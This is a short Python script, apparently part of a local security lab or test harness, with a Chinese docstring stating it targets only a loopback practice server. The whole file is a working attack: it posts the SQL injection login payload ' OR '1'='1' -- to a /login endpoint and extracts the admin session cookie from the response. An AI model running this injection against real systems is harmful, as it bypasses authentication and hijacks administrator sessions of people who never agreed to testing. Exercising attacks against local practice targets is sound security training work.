"""真实攻击验证：对本地靶机执行 SQL 注入登录并提取真实返回的 session Cookie。
仅连接本机回环地址 127.0.0.1:8081，不发起任何公网请求。靶机的启停由插件在
选中场景时统一负责，这里是纯粹的攻击逻辑，不掺杂拉起靶机这类环境准备工作。"""
import http.client
import re
import sys
import urllib.parse
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "targets"))
import common  # noqa: E402

HOST = common.HOST
PORT = 8081


def main():
    conn = http.client.HTTPConnection(HOST, PORT, timeout=3)
    payload = {"username": "' OR '1'='1' -- ", "password": "anything"}
    body = urllib.parse.urlencode(payload)
    headers = {"Content-Type": "application/x-www-form-urlencoded"}

    print("[*] 重放 SQL 注入登录以获取响应头 ...")
    conn.request("POST", "/login", body=body, headers=headers)
    resp = conn.getresponse()
    resp.read()
    set_cookie = resp.getheader("Set-Cookie") or ""
    conn.close()

    print(f"[mock->real] 响应头: Set-Cookie: {set_cookie}")
    match = re.search(r"session=([\w]+)", set_cookie)
    if match:
        print(f"[+] 提取到 admin session cookie: {match.group(1)}")
    else:
        print("[-] 未找到 session cookie")


if __name__ == "__main__":
    main()
